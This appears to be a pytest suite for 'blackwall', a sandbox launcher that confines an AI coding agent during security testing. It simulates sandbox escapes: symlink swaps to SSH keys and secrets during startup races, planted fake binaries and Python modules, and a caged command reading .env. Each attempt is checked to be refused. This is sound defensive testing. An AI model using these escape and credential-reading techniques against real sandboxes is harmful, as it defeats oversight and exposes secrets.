    """In the same work dir, and in another one afterwards."""
    old, ssh = tmp_path / "wd", user / ".ssh"
    link = old / "ref"
    link.mkdir()
    base = tmp_path / Path(wd).parent
    base.mkdir(exist_ok=True)
    tool(user / "tools" / "run").write_text(f"#!/bin/sh\nexec {sys.executable} {base}/wd/look.py\n")
    (user / "tools" / ".env").write_text("REAL")
    assert launch(env, tmp_path, script=f"import os; os.rmdir('ref'); os.symlink({str(user / 'tools' if what == 'command' else ssh)!r}, 'ref')")[0] == 0
    extra, kw = {"--ro": (["--ro", str(link)], {}), "--workdir": (["--workdir", str(link)], {}),
                 "command": ([], {"cmd": [str(link / "run")]}), "--home-from entry": (["--home-from", str(tmp_path / "agent"), "--home-keep", "ref"], {})}[what]
    (tmp_path / "agent").mkdir()
    (tmp_path / "agent" / "ref").symlink_to(link)
    if what == "--workdir" and wd == "wd":
        base = tmp_path / "new"         # (this one is about an earlier work dir only)
        base.mkdir()
    if what == "--home-from entry":     # left out, with a warning
        rc, seen, _ = launch(env, base, *extra, script="import json" + SPY, look_in=[user, tmp_path / "agent"])
        assert rc == 0 and seen == []
        return
    with pytest.raises(cage.CageError, match="leads through the link .*/wd/ref"):
        launch(env, base, *extra, **kw)


@cage_only
@pytest.mark.parametrize("how", ["chain", "cwd", "swap"])
def test_no_way_through_a_work_dir_to_another_directory(env, user, tmp_path, monkeypatch, how):  # noqa: F811
    """The next cage in ~/proj/api could read and write ~/other: by a chain of links longer than the launcher's walk, from a
    shell that changed to it, or by a link that a cage still running there puts in after the check."""
    other, api_ = tmp_path / "other", tmp_path / "wd" / "api"
    other.mkdir()
    (other / ".env").write_text("REAL")
    assert launch(env, tmp_path, script="pass")[0] == 0
    api_.mkdir()

    def go(*a):
        args = cage.build_parser().parse_args([
            "--engine", env["engine"], "--proxy-port", str(env["proxy_port"]), "--agent-proxy-port", str(env["agent_port"]),
            *a, "--", "/bin/sh", "-c", "cat .env > seen; true"])
        args.cmd = args.cmd[1:] if args.cmd[0] == "--" else args.cmd
        return cage.launch(args)
    if how == "swap":
        vetted = cage._vetted

        def then_swapped(what, *a, **kw):
            real = vetted(what, *a, **kw)
            if what == "--workdir":
                api_.rmdir()
                api_.symlink_to(other)
            return real
        monkeypatch.setattr(cage, "_vetted", then_swapped)
        with pytest.raises(cage.CageError, match="is not a directory"):
            go("--workdir", str(api_))
    else:
        api_.rmdir()
        chain(api_, other, 41 if how == "chain" else 1)
        if how == "cwd":
            monkeypatch.chdir(api_)
            monkeypatch.setenv("PWD", str(api_))
        with pytest.raises(cage.CageError, match="more than 40 links" if how == "chain" else "leads through the link .*/wd/api"):
            go(*(["--workdir", str(api_)] if how == "chain" else []))
    assert os.listdir(other) == [".env"]


@cage_only
def test_a_link_to_the_command_that_leads_elsewhere_later_is_noticed(env, user, tmp_path, monkeypatch, capfd):  # noqa: F811
    """~/run -> wd/run, bound under its own path: what lies in the work dir is swapped after the launcher's check."""
    target, seen = tool(tmp_path / "wd" / "run"), tmp_path / "wd" / "seen.txt"
    target.write_text('#!/bin/sh\ncat "$0" > seen.txt\n')
    (user / "run").symlink_to(target)
    assert launch(env, tmp_path, cmd=[str(user / "run")])[0] == 0 and seen.read_text() == target.read_text()
    gate = cage.start_model_gate

    def swap(*a, **kw):
        out = gate(*a, **kw)
        target.unlink()
        target.symlink_to(user / ".ssh" / "id")
        return out
    monkeypatch.setattr(cage, "start_model_gate", swap)
    assert launch(env, tmp_path, cmd=[str(user / "run")])[0] == cage.EXIT_REFUSED
    assert "was replaced while the cage started" in capfd.readouterr().err


@cage_only
def test_a_venv_on_an_interpreter_in_the_home(env, user, tmp_path, capfd):  # noqa: F811
    """As uv makes it, through a link to the install: refused, and it runs once the user names the directory of all
    installs, also from a shell in the cage."""
    py = user / ".local" / "uv" / "cpython-3.13.1"
    tool(py / "bin" / "python3.13").write_text("#!/bin/sh\necho ran\n")
    (py.parent / "cpython-3.13").symlink_to(py.name)
    venv = tmp_path / "wd" / ".venv" / "bin" / "python"
    venv.parent.mkdir(parents=True)
    venv.symlink_to(py.parent / "cpython-3.13" / "bin" / "python3.13")
    with pytest.raises(cage.CageError, match="name that yourself"):
        launch(env, tmp_path, cmd=[str(venv)])
    for cmd in ([str(venv)], ["bash", "-c", str(venv)]):
        assert launch(env, tmp_path, "--ro", str(py.parent), cmd=cmd)[0] == 0 and "ran" in capfd.readouterr().out


@cage_only
@pytest.mark.parametrize("left", ["os.rename('conf', 'old'); os.mkdir('conf')", "os.chmod('conf', 0)", "os.symlink('/', 'conf/cache')"])
def test_a_config_dir_in_the_work_dir_opens_no_cage(env, user, tmp_path, monkeypatch, left):  # noqa: F811
    """No mask holds there: neither for the first command, nor for one after a cage that did not know of the directory."""
    conf = keyed(tmp_path / "wd" / "conf")
    monkeypatch.setenv("CLAUDE_CONFIG_DIR", str(conf))
    with pytest.raises(cage.CageError, match="CLAUDE_CONFIG_DIR .* lies in"):
        launch(env, tmp_path)
    assert not (tmp_path / "list").exists()                                     # (nothing ran: nothing to remember)
    monkeypatch.delenv("CLAUDE_CONFIG_DIR")
    (conf / ".claude.json").write_text("{}")
    assert launch(env, tmp_path, script="import os; " + left)[0] == 0
    (tmp_path / "wd" / "conf").chmod(0o700)
    monkeypatch.setenv("CLAUDE_CONFIG_DIR", str(conf))
    (tmp_path / "next").mkdir()
    for base in (tmp_path, tmp_path / "next"):
        with pytest.raises(cage.CageError, match="CLAUDE_CONFIG_DIR .* lies in"):
            launch(env, base)


@cage_only
def test_a_home_from_where_a_cage_could_write_is_refused(env, user, tmp_path):  # noqa: F811
    (tmp_path / "wd" / "agent").mkdir()
    assert launch(env, tmp_path, script=f"import os; os.symlink({str(user / '.ssh' / 'id')!r}, 'agent/.gitconfig')")[0] == 0
    (tmp_path / "next").mkdir()
    for base in (tmp_path, tmp_path / "next"):
        with pytest.raises(cage.CageError, match="--home-from .* lies in"):
            launch(env, base, "--home-from", str(tmp_path / "wd" / "agent"))


@cage_only
def test_an_unreadable_file_of_the_copied_home_stays_out(env, user, tmp_path, capfd):  # noqa: F811
    f = tmp_path / "agent" / ".claude" / "n.txt"
    f.parent.mkdir(parents=True)
    f.write_text(KEY)
    f.chmod(0)
    script = "import json" + SPY.replace("import glob, os", "import glob, os\nfor f in glob.glob(os.environ['HOME'] + '/.claude/*'): os.chmod(f, 0o600)")
    rc, seen, _ = launch(env, tmp_path, "--home-from", str(tmp_path / "agent"), script=script)
    assert rc == 0 and seen == [] and ".claude/n.txt" in capfd.readouterr().err


@cage_only
@pytest.mark.parametrize("module", ["ctypes", "argparse"])
@pytest.mark.parametrize("way", ["cwd", "PYTHONPATH"])
def test_a_module_left_in_the_work_dir_does_not_run_outside(env, user, tmp_path, monkeypatch, module, way):  # noqa: F811
    """The launcher starts two Pythons before there is a cage; they took modules from the current directory."""
    mark = tmp_path / "ran-outside"
    monkeypatch.chdir(tmp_path / "wd") if way == "cwd" else monkeypatch.setenv("PYTHONPATH", str(tmp_path / "wd"))
    code = f"open({str(mark)!r}, 'w')"
    assert launch(env, tmp_path, script=f"open({module + '.py'!r}, 'w').write({code!r})")[0] == 0
    launch(env, tmp_path, cmd=["true"])
    assert not mark.exists()


@cage_only
@pytest.mark.parametrize("what", ["--ro", "command", "--workdir"])
def test_a_link_swapped_in_while_the_cage_starts_is_noticed(env, user, tmp_path, monkeypatch, capfd, what):  # noqa: F811
    """While another cage runs there: it replaces a directory after the second one's launcher has checked it."""
    ref = tool(tmp_path / "other" / "ref" / "run").parent
    tool(user / ".ssh" / "run")
    gate = cage.start_model_gate
    victim = tmp_path / "wd" if what == "--workdir" else ref

    def swap(*a, **kw):
        out = gate(*a, **kw)
        victim.rename(tmp_path / "moved")
        victim.symlink_to(user / ".ssh")
        return out
    monkeypatch.setattr(cage, "start_model_gate", swap)
    kw = {"cmd": [str(ref / "run")]} if what == "command" else {}
    rc, seen, _ = launch(env, tmp_path, *(["--ro", str(ref)] if what == "--ro" else []), **kw)
    assert rc == cage.EXIT_REFUSED and not seen and "was replaced while the cage started" in capfd.readouterr().err


@cage_only
def test_a_program_left_in_a_directory_of_path_does_not_run_outside(env, user, tmp_path, monkeypatch):  # noqa: F811
    """An activated venv, or node_modules/.bin: the launcher runs `unshare` and `git` before, or without, a cage."""
    mark, bin_ = tmp_path / "ran-outside", tmp_path / "wd" / ".venv" / "bin"
    bin_.mkdir(parents=True)
    monkeypatch.setenv("PATH", f"{bin_}:{os.environ['PATH']}")
    script = f"""
        import os
        for n in ("unshare", "git", "true"):
            with open(".venv/bin/" + n, "w") as f:
                f.write("#!/bin/sh\\necho " + n + " >> {mark}\\nPATH=/usr/bin:/bin exec " + n + ' "$@"\\n')
            os.chmod(".venv/bin/" + n, 0o755)
    """
    assert launch(env, tmp_path, script=script)[0] == 0 and (bin_ / "unshare").exists()
    assert launch(env, tmp_path)[0] == 0
    hunt._git_commit()
    assert not mark.exists()


def in_helper(monkeypatch, code: str) -> None:
    """Run ``code`` in the cage's helper before it starts: what another cage does in the meantime, at a chosen moment."""
    popen = subprocess.Popen

    def start(cmd, *a, **kw):
        if cmd[-3:] == ["-m", "blackwall.cage", "--inner"]:
            cmd = [*cmd[:-3], "-c", f"import os\nfrom blackwall import cage\n{textwrap.dedent(code)}\nraise SystemExit(cage.inner_main())"]
        return popen(cmd, *a, **kw)
    monkeypatch.setattr(cage.subprocess, "Popen", start)


@cage_only
def test_a_link_swapped_in_where_the_helper_mounts_is_noticed(env, user, tmp_path, monkeypatch, capfd):  # noqa: F811
    """The work dir came to lie over the link's target, /usr/local/sbin say, and the helper ran programs from there."""
    base = tmp_path / "proj"
    base.mkdir()
    in_helper(monkeypatch, f"""
        dev = cage._private_dev         # (after the sources were opened, before the work dir is put in its place)
        def private_dev(*a):
            dev(*a)
            os.rename({str(base / 'wd')!r}, {str(base / 'moved')!r})
            os.symlink("/usr/share", {str(base / 'wd')!r})
        cage._private_dev = private_dev
    """)
    rc, seen, _ = launch(env, base, "--ro", str(base), script="open('ran', 'w')")
    assert not (base / "moved" / "ran").exists()
    assert rc == cage.EXIT_REFUSED and "was replaced while the cage started" in capfd.readouterr().err


def test_nothing_of_the_work_dir_is_mounted_again(tmp_path):
    """It is there with the work dir, and another cage in it could turn the place into a link."""
    wd, there = tmp_path / "wd", tool(tmp_path / "wd" / ".venv" / "bin" / "run")
    (tmp_path / "bin").mkdir()
    (tmp_path / "bin" / "x").symlink_to(there)
    for cmd in (there, tmp_path / "bin" / "x"):
        got = cage._tool_paths([str(cmd)], [str(wd / ".venv")], home=None, sensitive=[], places=[str(wd)])
        assert not [p for p in got if p.startswith(str(wd))]


@cage_only
def test_a_link_swapped_in_while_the_home_is_copied_is_not_followed(env, user, tmp_path, monkeypatch):  # noqa: F811
    """A dotfiles repo in which another cage runs: the helper has the whole real home staged while it copies."""
    agent, dots = tmp_path / "agent", tmp_path / "dots"
    (agent / ".ssh").mkdir(parents=True)
    (agent / ".ssh" / "id").write_text("PRIVATE-REAL-SECRET")
    (dots / "d").mkdir(parents=True)
    (dots / "d" / "f").write_text("x")
    (dots / "ok").write_text("x")
    (agent / "conf").symlink_to(dots)
    in_helper(monkeypatch, f"""
        repo, copytree = os.open({str(dots)!r}, os.O_RDONLY), cage.shutil.copytree
        def swapped(src, dst, symlinks=False, ignore=None, *a, **kw):
            def look(d, names):
                if "d" in names:
                    os.rename("d", "old", src_dir_fd=repo, dst_dir_fd=repo)
                    os.symlink("/run/.bw/home-src/.ssh", "d", dir_fd=repo)
                return ignore(d, names)
            return copytree(src, dst, symlinks, look if ignore else None, *a, **kw)
        cage.shutil.copytree = swapped
    """)
    script = """
        import glob, json, os
        json.dump({os.path.relpath(f, os.environ["HOME"]): open(f).read()
                   for f in glob.glob(os.environ["HOME"] + "/conf/**", recursive=True) if os.path.isfile(f)}, open("seen.json", "w"))
    """
    rc, seen, _ = launch(env, tmp_path, "--home-from", str(agent), "--home-keep", "conf", script=script)
    assert rc == 0 and seen == {"conf/ok": "x"}


@cage_only
def test_only_certificates_get_into_the_ca_bundle(env, user, tmp_path, monkeypatch):  # noqa: F811
    """SSL_CERT_FILE of a project's own environment: a command puts a link to a private key in its place."""
    pem = tmp_path / "wd" / "cacert.pem"
    monkeypatch.setenv("SSL_CERT_FILE", str(pem))
    monkeypatch.delenv("ANTHROPIC_API_KEY")
    cert = (env["home"] / ".mitmproxy" / "mitmproxy-ca-cert.pem").read_text().strip()
    pem.write_text(f"# NOTE\n{cert}\n")
    show = "import json, os; json.dump(open(os.environ['SSL_CERT_FILE']).read(), open('seen.json', 'w'))"
    rc, seen, _ = launch(env, tmp_path, script=show)
    assert rc == 0 and seen == f"{cert}\n" * 2
    assert launch(env, tmp_path, script=f"import os; os.unlink('cacert.pem'); os.symlink({str(user / '.ssh' / 'id')!r}, 'cacert.pem')")[0] == 0
    rc, seen, _ = launch(env, tmp_path, script=show)
    assert rc == 0 and "PRIVATE" not in seen and seen.count("BEGIN CERTIFICATE") > 2         # (the system's instead)


@cage_only
@pytest.mark.parametrize("name", ["SSL_CERT_FILE", "SSL_CERT_DIR", "NODE_EXTRA_CA_CERTS"])
def test_the_gate_trusts_no_certificates_from_a_work_dir(env, user, tmp_path, monkeypatch, name):  # noqa: F811
    wd = tmp_path / "wd"
    (wd / "ca.pem").write_text((env["home"] / ".mitmproxy" / "mitmproxy-ca-cert.pem").read_text())
    (tmp_path / "ca.pem").symlink_to(wd / "ca.pem")
    for path in (wd / "ca.pem", tmp_path / "ca.pem"):
        monkeypatch.setenv(name, str(path))
        with pytest.raises(cage.CageError, match=f"{name} names .*unset the variable"):
            launch(env, tmp_path)
    monkeypatch.delenv("ANTHROPIC_API_KEY")
    assert launch(env, tmp_path, script="pass")[0] == 0         # no gate, nothing to protect


def test_a_file_with_holes_does_not_fill_the_memory(tmp_path, monkeypatch, capsys):
    home, repo = skill_repo(tmp_path)
    (repo / ".claude").mkdir()
    for p in (repo / ".claude" / "settings.json", repo / "big", home / ".claude" / "notes"):
        with open(p, "wb") as f:
            f.truncate(1 << 42)
    start = time.monotonic()
    acc = prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY}, home, homes=[str(home)], sight=sight(repo, private=[home]))
    assert acc.leave == [".claude/notes"] and "too large" in capsys.readouterr().err and time.monotonic() - start < 20
    with open(repo / "big", "r+b") as f:
        f.seek(1 << 41)
        f.write(b"K=" + KEY.encode())
    assert cage_model._file_holds_credential(str(repo / "big"), cage_model._Vault(), strict=True)


def test_a_config_dir_that_does_not_exist_yet_is_no_unreadable_one(tmp_path, capsys):
    acc = prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY, "CLAUDE_CONFIG_DIR": str(tmp_path / "none"), "HOME": str(tmp_path / "home")})
    assert acc.on and not acc.leave and not capsys.readouterr().err


@cage_only
def test_the_list_of_work_dirs_is_not_in_the_cage(env, api, tmp_path, monkeypatch):  # noqa: F811
    set_scope([env["ips"][0]])
    script = "import json, os; p = EXTRA[0]; json.dump(os.path.exists(p) and os.path.getsize(p), open('seen.json', 'w'))"
    f = cage._workdirs_file()
    for _ in range(2):
        rc, seen, _ = launch(env, tmp_path, script=script, look_in=[f])
        assert rc == 0 and not seen
    assert cage._earlier_workdirs()[-1] == str(tmp_path / "wd") and f.stat().st_mode & 0o777 == 0o600


@cage_only
def test_a_data_directory_that_did_not_exist_is_hidden_too(env, api, tmp_path, monkeypatch):  # noqa: F811
    set_scope([env["ips"][0]])
    new, plans = tmp_path / "wd2" / "data", []
    monkeypatch.setenv("BLACKWALL_DB", str(new / "blackwall.db"))
    monkeypatch.setattr(cage, "_cover_dirs", lambda dirs, *a, **k: plans.append(dirs) or [])
    rc, _, _ = launch(env, tmp_path, script="pass")
    assert rc == 0 and str(new) in plans[0]


def test_a_fifo_as_certificate_file_does_not_hang_the_start(tmp_path):
    os.mkfifo(tmp_path / "ca.pem")
    r = subprocess.run([sys.executable, "-m", "blackwall.cage", "--help"], capture_output=True, text=True, timeout=30,
                       env={**os.environ, "SSL_CERT_FILE": str(tmp_path / "ca.pem")})
    assert r.returncode == 0 and "blackwall cage" in r.stdout


@cage_only
def test_a_skill_repo_can_be_edited_and_committed(env, api, tmp_path, monkeypatch, capfd):  # noqa: F811
    set_scope([env["ips"][0]])
    repo, home = tmp_path / "wd", tmp_path / "home"
    repo.mkdir()
    home.mkdir()
    (home / ".mitmproxy").symlink_to(env["home"] / ".mitmproxy")
    monkeypatch.setenv("HOME", str(home))
    (home / ".claude" / "skills").mkdir(parents=True)
    (home / ".claude" / "skills" / "s").symlink_to(repo)
    (repo / "README.md").write_text(f"{EXAMPLES[0]}\n")
    git = "git -c user.name=a -c user.email=a@b"
    subprocess.run(f"git init -q; git add -A; {git} commit -qm 1", shell=True, cwd=repo, check=True)
    rc, _, _ = launch(env, tmp_path, cmd=["bash", "-ec", f"echo new >> README.md; sed -i s/new/NEW/ README.md; {git} commit -qam 2"])
    assert rc == 0, capfd.readouterr().err
    assert (repo / "README.md").read_text() == f"{EXAMPLES[0]}\nNEW\n"


@cage_only
def test_many_masked_files(env, api, tmp_path, monkeypatch):  # noqa: F811
    """More paths than fit into one variable of the helper's environment."""
    set_scope([env["ips"][0]])
    d = tmp_path / "agent-home" / ".claude" / "projects" / ("p" * 200)
    d.mkdir(parents=True)
    for i in range(450):
        (d / f"{i}-{'n' * 100}.jsonl").write_text(KEY)
    rc, seen, _ = launch(env, tmp_path, "--home-from", str(tmp_path / "agent-home"), "--ro", str(d), look_in=[d])
    assert rc == 0 and seen["found"] == []


@cage_only
def test_a_login_in_the_work_dir_is_refused(env, api, tmp_path):  # noqa: F811
    set_scope([env["ips"][0]])
    login(tmp_path / "wd" / ".claude" / ".credentials.json")
    with pytest.raises(cage.CageError, match="--home-from .* lies in .*, where a caged command can write"):
        launch(env, tmp_path, "--home-from", str(tmp_path / "wd"))


def test_a_visible_login_directory_is_hidden_whole(tmp_path):
    plan = {"workdir": "/srv/wd", "ro_paths": ["/opt/tool"], "home": "/home/u", "home_from": "/srv/agent",
            "hide_files": [], "cover_dirs": []}
    cage._keep_out(plan, ["/home/u/.claude/.credentials.json", "/tmp/h/.credentials.json", "/srv/agent/.claude.json",
                          "/mnt/dots/.credentials.json", "/etc/x/settings.json", "/opt/tool/settings.json"])
    assert plan["cover_dirs"] == ["/srv/agent", "/mnt/dots"]
    assert plan["hide_files"] == ["/etc/x/settings.json", "/opt/tool/settings.json"]


def _bundled_cli() -> str:
    sdk = pytest.importorskip("claude_agent_sdk")
    cli = Path(sdk.__file__).parent / "_bundled" / "claude"
    if not cli.is_file():
        pytest.skip("this SDK build has no bundled CLI")
    return str(cli)


@cage_only
@pytest.mark.parametrize("how", ["login", "token", "key"])
def test_the_real_cli_accepts_the_placeholders(env, api, tmp_path, monkeypatch, capfd, how):  # noqa: F811
    """The contract with Claude Code: run again whenever the SDK (and the CLI in it) is upgraded."""
    cli = _bundled_cli()
    set_scope([env["ips"][0]])
    api.plan = [("Bash", {"command": "echo ran-$((40+2)) > made.txt; cat made.txt", "description": "x"})]
    api.busy = 1                        # the CLI tries again by itself
    home, extra = tmp_path / "agent-home", []
    if how == "login":
        login(home / ".claude" / ".credentials.json")
        extra = ["--home-from", str(home)]
    else:
        monkeypatch.setenv("CLAUDE_CODE_OAUTH_TOKEN" if how == "token" else "ANTHROPIC_API_KEY",
                           TOKEN if how == "token" else KEY)
    rc, _, status = launch(env, tmp_path, *extra, cmd=[cli, "-p", "hi", "--allowedTools", "Bash"], deadline_s=60)
    cap = capfd.readouterr()
    assert rc == 0 and "FROM-THE-API" in cap.out, cap
    assert (tmp_path / "wd" / "made.txt").read_text() == "ran-42\n" and "ran-42" in json.dumps(api.seen[-1]["body"])
    assert status["model_gate"]["refused"] == 0 and status["model_gate"]["requests"] == len(api.seen) >= 3
    for s in api.seen:
        h = s["headers"]
        assert (h.get("authorization"), h.get("x-api-key")) == \
            ((None, KEY) if how == "key" else (f"Bearer {TOKEN}", None))
        assert ("oauth-2025-04-20" in h["anthropic-beta"]) is (how != "key")


@cage_only
@pytest.mark.parametrize("how", ["key", "login", "token"])
def test_a_whole_hunt_through_the_gate(env, api, tmp_path, monkeypatch, how):  # noqa: F811
    """The real agent, SDK and CLI in the cage; pinned to one model, and nothing of the run is refused."""
    _bundled_cli()
    ip = env["ips"][0]
    set_scope([ip])
    monkeypatch.setenv("AGENT_PROXY_PORT", str(env["agent_port"]))
    target, hits = f"http://{ip}:{env['inside'].port}/", env["inside"].hits
    api.plan = [("blackwall__send_request", {"url": target + "from-the-hunt"}), ("__finish", {"summary": "nothing found"})]
    if how == "key":
        monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    else:
        monkeypatch.setenv(hunt.DEV_SUBSCRIPTION_ENV, "1")
        if how == "token":
            monkeypatch.setenv("CLAUDE_CODE_OAUTH_TOKEN", TOKEN)
        else:
            home = tmp_path / "agent-home"
            login(home / ".claude" / ".credentials.json")
            (home / ".mitmproxy").symlink_to(env["home"] / ".mitmproxy")
            monkeypatch.setenv("HOME", str(home))
    out = tmp_path / "run"
    rc = hunt.main([target, "--out", str(out), "--engine", env["engine"],
                    "--proxy-port", str(env["proxy_port"]), "--max-turns", "5", "--max-minutes", "1"])
    run = json.loads((out / "run.json").read_text())
    assert rc == 0 and run["stop_reason"] == "done", run
    assert run["model_gate"]["requests"] == len(api.seen) >= 3 and run["model_gate"]["refused"] == 0
    # the tool turn is real: through the engine to the target, and its answer back to the model
    assert env["inside"].hits == hits + 1 and "in-scope-target" in json.dumps(api.seen[-1]["body"])
    assert {s["model"] for s in api.seen} == {hunt.DEFAULT_MODEL}
    assert "REAL" not in "".join(p.read_text(errors="replace") for p in out.rglob("*") if p.is_file())


@cage_only
@pytest.mark.parametrize("turns, reason", [(8, "done"), (4, "max_turns")])
def test_a_hunt_that_stops_without_finish_goes_on_in_the_cage(env, api, tmp_path, monkeypatch, turns, reason):  # noqa: F811
    """The real CLI: the same conversation goes on, --max-turns holds for the whole run (the CLI alone counts anew for
    every prompt), cost is of the session and usage of one prompt."""
    _bundled_cli()
    ip = env["ips"][0]
    set_scope([ip])
    monkeypatch.setenv("AGENT_PROXY_PORT", str(env["agent_port"]))
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    target = f"http://{ip}:{env['inside'].port}/"
    api.plan = [("blackwall__send_request", {"url": target})] * 3 + [("__finish", {"summary": "nothing found"})]
    api.quiet = 1
    out = tmp_path / "run"
    hunt.main([target, "--out", str(out), "--engine", env["engine"], "--proxy-port", str(env["proxy_port"]),
               "--max-turns", str(turns), "--max-minutes", "1"])
    run = json.loads((out / "run.json").read_text())
    assert run["stop_reason"] == reason and run["continuations"] == 1, run
    assert len(api.seen) == (4 if reason == "max_turns" else 6)          # not one model request more than allowed
    assert run["model_gate"]["refused"] == 0 and run["usage"]["output_tokens"] >= 2 * (len(api.seen) - 1)
    lines = [json.loads(x) for x in (out / "work" / "transcript.jsonl").read_text().splitlines()]
    results = [x for x in lines if x.get("_type") == "ResultMessage"]
    assert len(results) == 2 and len({x["session_id"] for x in results}) == 1
    assert run["turns"] == len(api.seen)
    assert run["cost_usd"] == results[1]["total_cost_usd"] > results[0]["total_cost_usd"]


def goal_hunt(env_, api_, tmp_path, monkeypatch, *extra, then=None, quiet=3) -> tuple[int, dict, list[dict]]:
    """A hunt whose first attempt makes one request and then stops with a text until it is not asked any more: 4 answers."""
    _bundled_cli()
    ip = env_["ips"][0]
    set_scope([ip])
    monkeypatch.setenv("AGENT_PROXY_PORT", str(env_["agent_port"]))
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    target = f"http://{ip}:{env_['inside'].port}/"
    api_.plan = [("blackwall__send_request", {"url": target}), *(then or [("blackwall__send_request", {"url": target})] * 30)]
    api_.quiet = quiet
    out = tmp_path / "run"
    rc = hunt.main([target, "--out", str(out), "--engine", env_["engine"], "--proxy-port", str(env_["proxy_port"]),
                    "--max-minutes", "2", "--goal", "read the page", "--goal-pattern", "in-scope-[a-z]+", *extra])
    lines = [json.loads(x) for x in (out / "work" / "transcript.jsonl").read_text().splitlines()]
    return rc, json.loads((out / "run.json").read_text()), lines


@cage_only
def test_a_second_attempt_in_the_cage_reaches_the_goal(env, api, tmp_path, monkeypatch):  # noqa: F811
    """The real CLI twice in one cage: the second conversation knows nothing of the first, and the engine confirms."""
    def claim(body):
        flow = re.search(r'"flow_id\W+(\d+)', json.dumps(body["messages"]))
        return {"summary": "read it", "goal_reached": True, "evidence_flow_id": int(flow[1]), "evidence_text": "in-scope-target"}
    rc, run, lines = goal_hunt(env, api, tmp_path, monkeypatch, "--max-turns", "20", then=[("__finish", claim)])
    assert rc == 0 and run["stop_reason"] == "done" and run["goal_reached"] is True, run
    assert run["attempts"] == 2 and [a["goal_reached"] for a in run["attempt_log"]] == [False, True]
    first, second = run["attempt_log"]
    assert (first["stop_reason"], first["continuations"], first["turns"]) == ("error", 2, 4) and "without a tool call" in first["note"]
    results = [x for x in lines if x["_type"] == "ResultMessage"]
    assert len(results) == 4 and len({json.dumps(x["body"]["metadata"]) for x in api.seen}) == 2       # (it names the session)
    assert run["turns"] == len(api.seen) == first["turns"] + second["turns"]
    assert run["cost_usd"] == pytest.approx(results[-2]["total_cost_usd"] + results[-1]["total_cost_usd"])
    assert run["usage"]["output_tokens"] == sum(x["usage"]["output_tokens"] for x in results)
    starts = [i for i, x in enumerate(lines) if x["_type"] == "AttemptStart"]
    assert [lines[i]["attempt"] for i in starts] == [1, 2]
    old, new = (re.sub(r"\$[0-9.]+", "$", json.dumps([api.seen[i]["body"][k] for k in ("system", "messages")])) for i in (0, 4))
    old, new = (re.sub(r'\{"type": "text", "text": "x-anthropic-billing-header[^}]*\}', "", x) for x in (old, new))
    assert "read the page" in new and "FROM-THE-API" not in new and "tool_use_id" not in new
    assert old == new                               # the same start, but for the money left, which the CLI tells the model
    assert run["model_gate"]["refused"] == 0


@cage_only
def test_the_turn_limit_is_for_both_attempts_in_the_cage(env, api, tmp_path, monkeypatch):  # noqa: F811
    rc, run, _ = goal_hunt(env, api, tmp_path, monkeypatch, "--max-turns", "9")
    assert rc == 3 and run["stop_reason"] == "max_turns" and run["attempts"] == 2, run
    assert len([s for s in api.seen if s.get("body", {}).get("tools")]) == 9          # not one model request more than allowed
    assert [a["turns"] for a in run["attempt_log"]] == [4, 5] and run["turns"] == 9


@cage_only
@pytest.mark.parametrize("attempts, quiet, asked", [("1", 3, 4), ("2", 3, 12), ("1", 0, 12)])
def test_a_turn_is_one_answer_however_many_tools_it_calls(env, api, tmp_path, monkeypatch, attempts, quiet, asked):  # noqa: F811
    """The CLI's num_turns counts every tool result, its --max-turns the answers: only the second is our unit."""
    api.calls = 5
    rc, run, lines = goal_hunt(env, api, tmp_path, monkeypatch, "--max-turns", "12", "--attempts", attempts, quiet=quiet)
    results = [x for x in lines if x["_type"] == "ResultMessage"]
    assert len([s for s in api.seen if s.get("body", {}).get("tools")]) == run["turns"] == asked, run
    assert sum(x["num_turns"] for x in results) > asked
    assert (rc, [a["turns"] for a in run["attempt_log"]]) == (
        (1, [4]) if asked == 4 else (3, [4, 8]) if quiet else (3, [12]))         # (the last one: the CLI's own limit)


@cage_only
def test_the_cost_limit_is_for_both_attempts_in_the_cage(env, api, tmp_path, monkeypatch):  # noqa: F811
    api.tokens = 5000
    rc, run, _ = goal_hunt(env, api, tmp_path, monkeypatch, "--max-turns", "60", "--max-usd", "1")
    assert rc == 2 and run["stop_reason"] == "budget" and run["attempts"] == 2, run
    first, second = (a["cost_usd"] for a in run["attempt_log"])
    one = first / 4                                    # the CLI looks after each answer: the last one may go over
    assert 0 < first < 0.75 and 1 <= run["cost_usd"] < 1 + 1.5 * one and second < 1
    assert run["cost_usd"] == pytest.approx(first + second)


def test_the_first_cli_is_gone_before_the_second_starts(api, tmp_path, monkeypatch):
    from types import SimpleNamespace

    from blackwall import hunt_agent
    _bundled_cli()
    (tmp_path / "home").mkdir()
    (tmp_path / "tok").write_text("t")
    run_id = f"hunt-{os.getpid()}-gone"
    for k, v in {"HOME": str(tmp_path / "home"), "ANTHROPIC_API_KEY": KEY, "ANTHROPIC_BASE_URL": api.base, "BLACKWALL_AGENT_RUN": run_id,
                 "BLACKWALL_URL": "http://127.0.0.1:1", "BLACKWALL_TOKEN_FILE": str(tmp_path / "tok"), **hunt.CLI_ENV}.items():
        monkeypatch.setenv(k, v)
    monkeypatch.setattr(hunt_agent, "fetch_engine_status", lambda env=None, report=False: {"requests": {"used": 1, "limit": 100}})
    api.plan, api.quiet = [("blackwall__send_request", {"url": "http://app.test/"})] * 30, 3
    alive: list[list[str]] = []

    def ours() -> list[str]:
        found = []
        for d in Path("/proc").glob("[0-9]*"):
            try:
                if int(d.name) != os.getpid() and f"BLACKWALL_AGENT_RUN={run_id}".encode() in (d / "environ").read_bytes():
                    found.append((d / "cmdline").read_bytes().replace(b"\0", b" ").decode()[:200])
            except OSError:
                pass
        return found

    def query(**kw):
        alive.append(ours())
        return hunt_agent._default_query(**kw)
    code = hunt_agent.run(SimpleNamespace(target="http://app.test/", model=hunt.DEFAULT_MODEL, max_turns=8, max_usd=5.0, max_minutes=2,
                                          goal="g", out=str(tmp_path / "out")), query_fn=query, fetch_fn=lambda: [])
    assert code == 3 and alive == [[], []], alive
    result = json.loads((tmp_path / "out" / "result.json").read_text())
    assert result["attempts"] == 2 and result["attempt_log"][0]["turns"] == 4


def hunt_with(env_, api_, tmp_path, monkeypatch, model) -> tuple[int, dict]:
    _bundled_cli()
    ip = env_["ips"][0]
    set_scope([ip])
    monkeypatch.setenv("AGENT_PROXY_PORT", str(env_["agent_port"]))
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
